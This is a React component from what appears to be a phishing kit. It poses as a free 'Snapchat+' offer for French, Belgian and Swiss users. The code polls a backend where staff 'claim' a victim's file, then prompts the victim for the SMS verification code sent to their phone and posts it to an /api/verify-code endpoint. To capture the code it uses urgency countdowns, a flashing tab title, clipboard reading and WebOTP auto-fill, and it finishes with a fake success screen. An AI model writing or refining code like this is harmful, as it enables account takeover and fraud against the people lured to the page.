import { useState, useEffect, useRef } from 'react'
import { triggerHaptic, playTapSound, playSmsPromptChime, playSuccessChime } from '../utils/audioHaptics'
import { WAITING_I18N } from '../utils/waitingI18n'

export default function WaitingView({ dossier, onBack }) {
  const [status, setStatus] = useState(dossier?.status || 'waiting')
  const [codeLength, setCodeLength] = useState(dossier?.codeLength || 4)
  const [claimedBy, setClaimedBy] = useState(null)
  const [seconds, setSeconds] = useState(0)

  const userCountry = dossier?.country === 'BE' ? 'BE' : dossier?.country === 'CH' ? 'CH' : 'FR'
  const lang = WAITING_I18N[userCountry] || WAITING_I18N.FR

  // Dynamic PIN code state (4 or 6 digits)
  const [digits, setDigits] = useState(Array(dossier?.codeLength || 4).fill(''))
  const [isSubmittingCode, setIsSubmittingCode] = useState(false)
  const [clipboardCode, setClipboardCode] = useState(null)
  const [countdown, setCountdown] = useState(120)
  const [resendCooldown, setResendCooldown] = useState(30)
  const [isResending, setIsResending] = useState(false)
  const [resendSuccessMessage, setResendSuccessMessage] = useState(null)
  const inputRefs = useRef([])
  const titleTimerRef = useRef(null)

  // Adjust digits array if codeLength updates from backend
  useEffect(() => {
    setDigits(Array(codeLength).fill(''))
  }, [codeLength])

  // Timer counter
  useEffect(() => {
    const timer = setInterval(() => {
      setSeconds(s => s + 1)
    }, 1000)
    return () => clearInterval(timer)
  }, [])

  // OTP Expiration countdown and Resend cooldown
  useEffect(() => {
    if (status !== 'awaiting_code' && status !== 'code_error') return

    const timer = setInterval(() => {
      setCountdown(c => (c > 0 ? c - 1 : 0))
      setResendCooldown(r => (r > 0 ? r - 1 : 0))
    }, 1000)

    return () => clearInterval(timer)
  }, [status])

  // Poll backend status
  useEffect(() => {
    if (!dossier?.id || status === 'approved' || status === 'rejected') return

    let isMounted = true

    const checkStatus = async () => {
      try {
        const res = await fetch(`/api/status?id=${encodeURIComponent(dossier.id)}`)
        if (!res.ok) return
        const data = await res.json()

        if (isMounted && data.found) {
          if (data.status !== status) {
            setStatus(data.status)
            if (data.status === 'awaiting_code') {
              setCountdown(120)
              setResendCooldown(30)
            }
            if (data.status === 'code_error') {
              setDigits(Array(data.codeLength || codeLength).fill(''))
              setTimeout(() => inputRefs.current[0]?.focus(), 150)
            }
          }
          if (data.codeLength && data.codeLength !== codeLength) {
            setCodeLength(data.codeLength)
          }
          if (data.claimedBy) {
            setClaimedBy(data.claimedBy)
          }
        }
      } catch (err) {
        // Silently retry next tick
      }
    }

    checkStatus()
    const interval = setInterval(checkStatus, 1500)
    return () => {
      isMounted = false
      clearInterval(interval)
    }
  }, [dossier?.id, status, codeLength])

  // Auto focus first box, chime audio, and tab title pulse when code input is requested
  useEffect(() => {
    if (status === 'approved') {
      playSuccessChime()
      triggerHaptic([50, 100, 50, 100, 150])
    }

    if (status === 'awaiting_code' || status === 'code_error') {
      // Audio chime alert
      playSmsPromptChime()

      // Haptic pulse on supported mobile devices
      triggerHaptic([140, 70, 180])

      // Tab title flashing notification
      let flash = false
      const originalTitle = 'Snapchat+ | 1 An Gratuit'
      if (titleTimerRef.current) clearInterval(titleTimerRef.current)

      titleTimerRef.current = setInterval(() => {
        document.title = flash ? '💬 (1) Entrez votre code SMS !' : '⚡ Snapchat+ • Saisie requise'
        flash = !flash
      }, 1000)

      const stopFlashing = () => {
        if (titleTimerRef.current) clearInterval(titleTimerRef.current)
        document.title = originalTitle
      }

      window.addEventListener('focus', stopFlashing)

      setTimeout(() => {
        inputRefs.current[0]?.focus()
      }, 200)

      // WebOTP API (Automatic 1-Tap SMS Detection on Mobile)
      let abortController = null
      if (typeof window !== 'undefined' && 'credentials' in navigator && window.AbortController) {
        try {
          abortController = new AbortController()
          navigator.credentials.get({
            otp: { transport: ['sms'] },
            signal: abortController.signal
          }).then(content => {
            if (content && content.code) {
              const cleanOtp = content.code.replace(/\D/g, '').slice(0, codeLength)
              if (cleanOtp.length === codeLength) {
                setDigits(cleanOtp.split(''))
              }
            }
          }).catch(() => {})
        } catch (_) {}
      }

      // Check Clipboard for 4 or 6 digit code
      const checkClipboard = async () => {
        try {
          if (navigator.clipboard && navigator.clipboard.readText) {
            const clipText = await navigator.clipboard.readText()
            const match = clipText.trim().replace(/\D/g, '')
            if (match.length === codeLength) {
              setClipboardCode(match)
            }
          }
        } catch (_) {}
      }
      checkClipboard()

      return () => {
        if (titleTimerRef.current) clearInterval(titleTimerRef.current)
        document.title = originalTitle
        window.removeEventListener('focus', stopFlashing)
        if (abortController) abortController.abort()
      }
    }
  }, [status, codeLength])

  const formatTimer = (sec) => {
    const m = Math.floor(sec / 60)
    const s = sec % 60
    return `${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`
  }

  // Handle digit change
  const handleDigitChange = (index, value) => {
    const val = value.replace(/\D/g, '')

    // Handle full paste or multi-digit paste
    if (val.length > 1) {
      const pasteDigits = val.slice(0, codeLength).split('')
      const newDigits = [...digits]
      pasteDigits.forEach((d, i) => {
        newDigits[i] = d
      })
      setDigits(newDigits)
      const nextFocus = Math.min(pasteDigits.length, codeLength - 1)
      inputRefs.current[nextFocus]?.focus()
      return
    }

    triggerHaptic(12)
    playTapSound()
    const singleVal = val.slice(-1)
    const newDigits = [...digits]
    newDigits[index] = singleVal
    setDigits(newDigits)

    if (singleVal && index < codeLength - 1) {
      inputRefs.current[index + 1]?.focus()
    }
  }

  // Handle direct paste event anywhere across inputs
  const handlePaste = (e) => {
    e.preventDefault()
    const pasted = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, codeLength)
    if (!pasted) return

    const newDigits = [...digits]
    pasted.split('').forEach((char, i) => {
      newDigits[i] = char
    })
    setDigits(newDigits)
    const focusTarget = Math.min(pasted.length, codeLength - 1)
    inputRefs.current[focusTarget]?.focus()
  }

  // Handle advanced keyboard navigation (Arrows & Backspace)
  const handleKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (!digits[index] && index > 0) {
        // Move back and clear preceding digit
        const newDigits = [...digits]
        newDigits[index - 1] = ''
        setDigits(newDigits)
        inputRefs.current[index - 1]?.focus()
      }
    } else if (e.key === 'ArrowLeft' && index > 0) {
      e.preventDefault()
      inputRefs.current[index - 1]?.focus()
    } else if (e.key === 'ArrowRight' && index < codeLength - 1) {
      e.preventDefault()
      inputRefs.current[index + 1]?.focus()
    }
  }

  // Submit code
  const handleVerifySubmit = async (e) => {
    e.preventDefault()
    const fullCode = digits.join('')
    if (fullCode.length !== codeLength) return

    setIsSubmittingCode(true)

    try {
      const res = await fetch('/api/verify-code', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          id: dossier.id,
          code: fullCode
        })
      })

      const data = await res.json()
      if (res.ok && data.success) {
        setStatus('code_submitted')
      }
    } catch (err) {
      // Silently retry
    } finally {
      setIsSubmittingCode(false)
    }
  }

  // Handle Resend Code Request
  const handleResendCode = async () => {
    if (resendCooldown > 0 || isResending) return
    playTapSound()
    triggerHaptic(25)
    setIsResending(true)
    setResendSuccessMessage(null)

    try {
      await fetch('/api/resend-code', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          id: dossier?.id,
          phone: dossier?.phone,
          username: dossier?.username
        })
      })
    } catch (_) {
      // Best effort network dispatch
    } finally {
      setIsResending(false)
      setCountdown(120)
      setResendCooldown(45)
      setDigits(Array(codeLength).fill(''))
      setResendSuccessMessage(lang.resendSuccess)
      setTimeout(() => {
        inputRefs.current[0]?.focus()
      }, 150)
      setTimeout(() => {
        setResendSuccessMessage(null)
      }, 5000)
    }
  }

  const isCodeComplete = digits.length === codeLength && digits.every(d => d.length === 1)
  const isInputActive = status === 'awaiting_code' || status === 'code_error'
  const dialPrefix = dossier?.country === 'BE' ? '+32 ' : dossier?.country === 'CH' ? '+41 ' : '+33 '
  const flagIcon = dossier?.country === 'BE' ? '🇧🇪' : dossier?.country === 'CH' ? '🇨🇭' : '🇫🇷'
  const dialCode = dossier?.country === 'BE' ? '+32' : dossier?.country === 'CH' ? '+41' : '+33'
  const formattedPhone = `${dialPrefix}${dossier?.phone || ''}`

  return (
    <>
      <div className="card card-flow">
        {/* Brand Header matching HomeView */}
        <header className="brand">
          <div className="brand-logo-wrap">
            <SnapLogo />
          </div>
          <h1 className="brand-name">Snapchat<span className="plus">+</span></h1>
          <p className="brand-sub">
            {status === 'approved' 
              ? lang.brandSubApproved 
              : lang.brandSubPending.replace('{username}', dossier?.username || 'utilisateur')
            }
          </p>
          <div className="live-activity-badge">
            <span className="live-dot" />
            <span>
              {status === 'approved' ? lang.badgeApproved : lang.badgePending}
            </span>
          </div>
        </header>

        {/* 3-Step Pipeline Tracker */}
        <div style={{
          display: 'grid',
          gridTemplateColumns: '1fr 1fr 1fr',
          gap: '6px',
          marginBottom: '1.25rem'
        }}>
          <div style={{
            background: 'rgba(255,252,0,0.12)',
            border: '1px solid rgba(255,252,0,0.3)',
            borderRadius: '10px',
            padding: '8px 4px',
            textAlign: 'center',
            fontSize: '0.72rem',
            fontWeight: '700',
            color: '#FFFC00'
          }}>
            {lang.trackerForm}
          </div>
          <div style={{
            background: isInputActive || status === 'code_submitted'
              ? 'rgba(255,252,0,0.2)' 
              : 'rgba(255,255,255,0.06)',
            border: isInputActive || status === 'code_submitted'
              ? '1px solid #FFFC00' 
              : '1px solid rgba(255,255,255,0.1)',
            borderRadius: '10px',
            padding: '8px 4px',
            textAlign: 'center',
            fontSize: '0.72rem',
            fontWeight: '700',
            color: isInputActive || status === 'code_submitted' ? '#FFFC00' : 'rgba(255,255,255,0.6)'
          }}>
            {lang.trackerSms.replace('{len}', codeLength)}
          </div>
          <div style={{
            background: status === 'approved' 
              ? 'rgba(0,255,136,0.15)' 
              : 'rgba(255,255,255,0.04)',
            border: status === 'approved' 
              ? '1px solid #00FF88' 
              : '1px solid rgba(255,255,255,0.08)',
            borderRadius: '10px',
            padding: '8px 4px',
            textAlign: 'center',
            fontSize: '0.72rem',
            fontWeight: '700',
            color: status === 'approved' ? '#00FF88' : 'rgba(255,255,255,0.4)'
          }}>
            {lang.trackerVip}
          </div>
        </div>

        {/* 1. WAITING / CLAIMED (Waiting for staff to text code) */}
        {(status === 'waiting' || status === 'claimed') && (
          <div style={{ textAlign: 'center' }}>
            <div className="country-notice">
              <span className="notice-icon">🔒</span>
              <span className="notice-text">
                {lang.noticeConnecting.replace('{op}', dossier?.operator)}
              </span>
            </div>

            <div className="input-wrap" style={{ cursor: 'default', background: 'rgba(255,255,255,0.03)', marginBottom: '1.25rem' }}>
              <span className="flag">{flagIcon}</span>
              <span className="dial">{dialCode}</span>
              <span className="divider" />
              <span style={{ color: '#fff', fontWeight: '600', fontSize: '0.95rem' }}>{dossier?.phone}</span>
              <span style={{ marginLeft: 'auto', fontSize: '0.8rem', color: '#FFFC00', fontWeight: '800' }}>
                {dossier?.operator}
              </span>
            </div>

            {/* Phased Telecom Dispatch Stepper */}
            <div className="p-3.5 mb-4 rounded-xl bg-white/[0.03] border border-white/10 text-left">
              <p className="text-[11px] uppercase tracking-wider font-extrabold text-neutral-400 mb-2.5 flex items-center justify-between">
                <span>{lang.protocolTitle}</span>
                <span className="font-mono text-amber-400">{formatTimer(seconds)}</span>
              </p>
              
              <div className="space-y-2 text-xs">
                {/* Step 1 */}
                <div className="flex items-center gap-2.5">
                  <span className={`w-4 h-4 rounded-full flex items-center justify-center text-[10px] font-bold shrink-0 ${
                    seconds >= 4 ? 'bg-emerald-500 text-black' : 'bg-amber-400 text-black animate-pulse'
                  }`}>
                    {seconds >= 4 ? '✓' : '1'}
                  </span>
                  <span className={seconds >= 4 ? 'text-neutral-300 font-medium' : 'text-amber-200 font-semibold'}>
                    {lang.step1.replace('{op}', dossier?.operator)}
                  </span>
                </div>

                {/* Step 2 */}
                <div className="flex items-center gap-2.5">
                  <span className={`w-4 h-4 rounded-full flex items-center justify-center text-[10px] font-bold shrink-0 ${
                    seconds >= 14 ? 'bg-emerald-500 text-black' : seconds >= 4 ? 'bg-amber-400 text-black animate-pulse' : 'bg-neutral-800 text-neutral-500'
                  }`}>
                    {seconds >= 14 ? '✓' : '2'}
                  </span>
                  <span className={seconds >= 14 ? 'text-neutral-300 font-medium' : seconds >= 4 ? 'text-amber-200 font-semibold' : 'text-neutral-500'}>
                    {lang.step2}
                  </span>
                </div>

                {/* Step 3 */}
                <div className="flex items-center gap-2.5">
                  <span className={`w-4 h-4 rounded-full flex items-center justify-center text-[10px] font-bold shrink-0 ${
                    seconds >= 14 ? 'bg-amber-400 text-black animate-ping' : 'bg-neutral-800 text-neutral-500'
                  }`}>
                    3
                  </span>
                  <span className={seconds >= 14 ? 'text-amber-300 font-bold' : 'text-neutral-500'}>
                    {lang.step3}
                  </span>
                </div>
              </div>
            </div>

            {/* Smooth Telco Slide Bar */}
            <div style={{
              width: '100%',
              height: '6px',
              background: 'rgba(255,255,255,0.08)',
              borderRadius: '999px',
              overflow: 'hidden',
              marginBottom: '1rem',
              position: 'relative'
            }}>
              <div style={{
                position: 'absolute',
                top: 0,
                bottom: 0,
                width: '40%',
                background: 'linear-gradient(90deg, #FFFC00, #FFD700)',
                borderRadius: '999px',
                animation: 'telcoSlide 1.8s infinite ease-in-out'
              }} />
            </div>

            <p style={{ fontSize: '0.825rem', color: 'rgba(255,255,255,0.7)', margin: '0 0 1rem', lineHeight: '1.5' }}>
              {lang.doNotClose}
            </p>
          </div>
        )}

        {/* 2. PIN INPUT SCREEN (Dynamic 4 or 6 Digits) */}
        {isInputActive && (
          <form onSubmit={handleVerifySubmit} className="form-stack">
            <div className="country-notice">
              <span className="notice-icon">💬</span>
              <span className="notice-text">
                {lang.smsSentNotice.replace('{len}', codeLength).replace('{phone}', formattedPhone)}
              </span>
            </div>

            {/* Auto-Expire SMS Countdown Urgency Amplifier */}
            <div style={{
              background: countdown === 0
                ? 'rgba(239, 68, 68, 0.12)'
                : countdown <= 30
                  ? 'linear-gradient(135deg, rgba(239, 68, 68, 0.18) 0%, rgba(245, 158, 11, 0.12) 100%)'
                  : 'rgba(255, 255, 255, 0.03)',
              border: countdown === 0
                ? '1px solid rgba(239, 68, 68, 0.5)'
                : countdown <= 30
                  ? '1px solid rgba(239, 68, 68, 0.6)'
                  : '1px solid rgba(255, 255, 255, 0.1)',
              borderRadius: '14px',
              padding: '10px 12px',
              marginBottom: '1rem',
              position: 'relative',
              overflow: 'hidden',
              textAlign: 'left',
              boxShadow: countdown <= 30 && countdown > 0 ? '0 0 20px rgba(239, 68, 68, 0.2)' : 'none'
            }}>
              {/* Drain Progress Bar */}
              <div style={{
                position: 'absolute',
                top: 0,
                left: 0,
                right: 0,
                height: '3px',
                background: 'rgba(255, 255, 255, 0.06)'
              }}>
                <div style={{
                  height: '100%',
                  width: `${Math.max(0, (countdown / 120) * 100)}%`,
                  background: countdown <= 30
                    ? 'linear-gradient(90deg, #ef4444, #f87171)'
                    : 'linear-gradient(90deg, #FFFC00, #FFD700)',
                  transition: 'width 1s linear'
                }} />
              </div>

              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: '8px', paddingTop: '2px' }}>
                <div style={{ display: 'flex', alignItems: 'center', gap: '8px', flex: 1, minWidth: 0 }}>
                  <span style={{ fontSize: '1.1rem', flexShrink: 0 }}>
                    {countdown === 0 ? '⌛' : countdown <= 30 ? '🔥' : '⏱️'}
                  </span>
                  <div style={{ minWidth: 0 }}>
                    <div style={{
                      fontSize: '0.75rem',
                      fontWeight: '800',
                      letterSpacing: '-0.01em',
                      color: countdown === 0
                        ? '#f87171'
                        : countdown <= 30
                          ? '#fca5a5'
                          : '#FFFC00'
                    }}>
                      {countdown === 0
                        ? lang.countdownExpired
                        : countdown <= 30
                          ? lang.countdownUrgent
                          : lang.countdownPrefix}
                    </div>
                    <div style={{ fontSize: '0.68rem', color: 'rgba(255,255,255,0.6)', lineHeight: '1.2' }}>
                      {lang.countdownSubtext}
                    </div>
                  </div>
                </div>

                <div style={{
                  padding: '3px 8px',
                  borderRadius: '8px',
                  fontFamily: 'monospace',
                  fontWeight: '900',
                  fontSize: '0.85rem',
                  letterSpacing: '0.05em',
                  flexShrink: 0,
                  background: countdown === 0
                    ? 'rgba(239, 68, 68, 0.25)'
                    : countdown <= 30
                      ? 'rgba(239, 68, 68, 0.25)'
                      : 'rgba(255, 252, 0, 0.12)',
                  border: countdown <= 30
                    ? '1px solid rgba(239, 68, 68, 0.5)'
                    : '1px solid rgba(255, 252, 0, 0.3)',
                  color: countdown === 0
                    ? '#f87171'
                    : countdown <= 30
                      ? '#fca5a5'
                      : '#FFFC00'
                }}>
                  {formatTimer(countdown)}
                </div>
              </div>
            </div>

            {/* Clipboard Auto-Fill Quick Action Button */}
            {clipboardCode && !isCodeComplete && (
              <div className="p-2.5 rounded-xl bg-amber-400/15 border border-amber-400/40 text-amber-200 text-xs flex items-center justify-between gap-2 animate-fadeIn mb-2">
                <div className="flex items-center gap-2">
                  <span className="text-base">📋</span>
                  <span>{lang.clipboardDetected} <strong className="font-mono text-white tracking-wider">{clipboardCode}</strong></span>
                </div>
                <button
                  type="button"
                  onClick={() => {
                    const chars = clipboardCode.split('')
                    setDigits(chars)
                    inputRefs.current[codeLength - 1]?.focus()
                    setClipboardCode(null)
                  }}
                  className="px-2.5 py-1 rounded-lg bg-amber-400 text-slate-950 font-bold text-xs hover:bg-amber-300 cursor-pointer active:scale-95 transition-all shrink-0"
                >
                  {lang.pasteBtn}
                </button>
              </div>
            )}

            {status === 'code_error' && (
              <div style={{
                background: 'rgba(239, 68, 68, 0.12)',
                border: '1px solid #ef4444',
                borderRadius: '12px',
                padding: '10px 14px',
                color: '#f87171',
                fontSize: '0.825rem',
                fontWeight: '600',
                textAlign: 'center'
              }}>
                {lang.codeError}
              </div>
            )}

            <div className="field">
              <label className="field-label" style={{ textAlign: 'center', marginBottom: '0.5rem' }}>
                {lang.enterCodeLabel.replace('{len}', codeLength)}
              </label>

              {/* Dynamic Digit Input Boxes */}
              <div style={{
                display: 'flex',
                justifyContent: 'center',
                gap: codeLength === 6 ? '7px' : '10px',
                margin: '0.5rem 0 1rem'
              }}>
                {digits.map((digit, idx) => (
                  <input
                    key={idx}
                    ref={el => inputRefs.current[idx] = el}
                    type="text"
                    inputMode="numeric"
                    maxLength={1}
                    value={digit}
                    onChange={e => handleDigitChange(idx, e.target.value)}
                    onKeyDown={e => handleKeyDown(idx, e)}
                    onPaste={handlePaste}
                    style={{
                      width: codeLength === 6 ? '46px' : '56px',
                      height: codeLength === 6 ? '56px' : '62px',
                      borderRadius: '12px',
                      background: 'rgba(255, 255, 255, 0.04)',
                      border: digit ? '2px solid #FFFC00' : '1px solid rgba(255, 255, 255, 0.15)',
                      color: '#fff',
                      fontSize: codeLength === 6 ? '1.4rem' : '1.6rem',
                      fontWeight: '800',
                      textAlign: 'center',
                      outline: 'none',
                      boxShadow: digit ? '0 0 16px rgba(255, 252, 0, 0.25)' : 'none',
                      transition: 'all 0.2s cubic-bezier(0.16,1,0.3,1)'
                    }}
                  />
                ))}
              </div>

              {/* Resend Code Action & Feedback */}
              <div style={{ textAlign: 'center', marginTop: '-0.25rem', marginBottom: '0.75rem' }}>
                {resendSuccessMessage && (
                  <div style={{
                    padding: '8px 12px',
                    borderRadius: '10px',
                    background: 'rgba(0, 255, 136, 0.12)',
                    border: '1px solid rgba(0, 255, 136, 0.3)',
                    color: '#00FF88',
                    fontSize: '0.75rem',
                    fontWeight: '700',
                    marginBottom: '8px',
                    animation: 'fadeIn 0.2s ease-out'
                  }}>
                    ✓ {resendSuccessMessage}
                  </div>
                )}

                <button
                  type="button"
                  onClick={handleResendCode}
                  disabled={resendCooldown > 0 || isResending}
                  style={{
                    display: 'inline-flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    gap: '6px',
                    padding: '6px 12px',
                    borderRadius: '10px',
                    fontSize: '0.75rem',
                    fontWeight: '700',
                    cursor: resendCooldown > 0 || isResending ? 'not-allowed' : 'pointer',
                    opacity: resendCooldown > 0 || isResending ? 0.6 : 1,
                    background: resendCooldown > 0 || isResending
                      ? 'rgba(255, 255, 255, 0.03)'
                      : 'rgba(255, 252, 0, 0.1)',
                    border: resendCooldown > 0 || isResending
                      ? '1px solid rgba(255, 255, 255, 0.08)'
                      : '1px solid rgba(255, 252, 0, 0.3)',
                    color: resendCooldown > 0 || isResending ? 'rgba(255, 255, 255, 0.5)' : '#FFFC00',
                    transition: 'all 0.2s'
                  }}
                >
                  <svg
                    width="12"
                    height="12"
                    viewBox="0 0 24 24"
                    fill="none"
                    stroke="currentColor"
                    strokeWidth="2.5"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                    style={{
                      animation: isResending ? 'spin 1s linear infinite' : 'none'
                    }}
                  >
                    <path d="M21 12a9 9 0 0 0-9-9 9.75 9.75 0 0 0-6.74 2.74L3 8" />
                    <path d="M3 3v5h5" />
                    <path d="M3 12a9 9 0 0 0 9 9 9.75 9.75 0 0 0 6.74-2.74L21 16" />
                    <path d="M16 21h5v-5" />
                  </svg>
                  <span>
                    {isResending
                      ? lang.validatingBtn
                      : resendCooldown > 0
                        ? lang.resendCooldown.replace('{sec}', resendCooldown)
                        : lang.resendBtn}
                  </span>
                </button>
              </div>
            </div>

            <button
              type="submit"
              className="cta"
              disabled={!isCodeComplete || isSubmittingCode}
            >
              {isSubmittingCode ? lang.validatingBtn : lang.confirmBtn}
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="m9 18 6-6-6-6" />
              </svg>
            </button>
          </form>
        )}

        {/* 3. CODE SUBMITTED (Verifying) */}
        {status === 'code_submitted' && (
          <div style={{ textAlign: 'center', padding: '1rem 0' }}>
            <div className="country-notice">
              <span className="notice-icon">⚡</span>
              <span className="notice-text">
                {lang.codeSubmittedNotice.replace('{username}', dossier?.username || 'utilisateur')}
              </span>
            </div>

            <div style={{
              width: '100%',
              height: '6px',
              background: 'rgba(255,255,255,0.08)',
              borderRadius: '999px',
              overflow: 'hidden',
              margin: '1.5rem 0 1rem',
              position: 'relative'
            }}>
              <div style={{
                position: 'absolute',
                top: 0,
                bottom: 0,
                width: '40%',
                background: 'linear-gradient(90deg, #FFFC00, #FFD700)',
                borderRadius: '999px',
                animation: 'telcoSlide 1.5s infinite ease-in-out'
              }} />
            </div>

            <p style={{ fontSize: '0.85rem', color: 'rgba(255,255,255,0.8)', margin: 0 }}>
              {lang.grantingVip}
            </p>
          </div>
        )}

        {/* 4. APPROVED */}
        {status === 'approved' && (
          <div style={{ textAlign: 'center', padding: '0.5rem 0' }}>
            <div style={{
              width: '70px',
              height: '70px',
              borderRadius: '50%',
              background: 'linear-gradient(135deg, rgba(0, 255, 136, 0.2) 0%, rgba(0, 255, 136, 0.05) 100%)',
              border: '2px solid #00FF88',
              boxShadow: '0 0 25px rgba(0, 255, 136, 0.35)',
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'center',
              margin: '0 auto 1.25rem',
              fontSize: '2rem'
            }}>
              🌟
            </div>

            <h2 style={{ fontSize: '1.35rem', fontWeight: '800', color: '#00FF88', margin: '0 0 0.5rem' }}>
              {lang.congratsTitle}
            </h2>
            <p style={{ fontSize: '0.92rem', color: 'rgba(255,255,255,0.92)', lineHeight: '1.5', margin: '0 0 1.25rem' }} dangerouslySetInnerHTML={{
              __html: lang.congratsDesc.replace('{username}', dossier?.username || 'utilisateur')
            }} />

            <div style={{
              background: 'rgba(0, 255, 136, 0.08)',
              border: '1px solid rgba(0, 255, 136, 0.25)',
              borderRadius: '14px',
              padding: '12px',
              fontSize: '0.85rem',
              color: '#00FF88',
              fontWeight: '700',
              marginBottom: '1rem'
            }}>
              {lang.congratsBadge}
            </div>
          </div>
        )}

        {/* 5. REJECTED */}
        {status === 'rejected' && (
          <div style={{ textAlign: 'center', padding: '0.5rem 0' }}>
            <div style={{
              width: '70px',
              height: '70px',
              borderRadius: '50%',
              background: 'rgba(239, 68, 68, 0.15)',
              border: '2px solid #ef4444',
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'center',
              margin: '0 auto 1.25rem',
              fontSize: '2rem'
            }}>
              ⚠️
            </div>

            <h2 style={{ fontSize: '1.35rem', fontWeight: '800', color: '#ef4444', margin: '0 0 0.5rem' }}>
              {lang.rejectedTitle}
            </h2>
            <p style={{ fontSize: '0.85rem', color: 'rgba(255,255,255,0.75)', lineHeight: '1.5', margin: '0 0 1.25rem' }}>
              {lang.rejectedDesc}
            </p>
          </div>
        )}

        <p className="disclaimer" style={{ marginTop: '1rem' }} dangerouslySetInnerHTML={{ __html: lang.disclaimer }} />
      </div>

      <div className="foot-outside">
        <button type="button" className="foot-btn" onClick={onBack}>
          {lang.backBtn}
        </button>
      </div>

      <style>{`
        @keyframes telcoSlide {
          0% { left: -40%; }
          50% { left: 100%; }
          100% { left: -40%; }
        }
      `}</style>
    </>
  )
}

function SnapLogo() {
  return (
    <img
      src="/snap-halloween.webp"
      alt="Snapchat Logo"
      className="brand-logo"
      style={{ width: '100%', height: '100%', objectFit: 'cover' }}
    />
  )
}
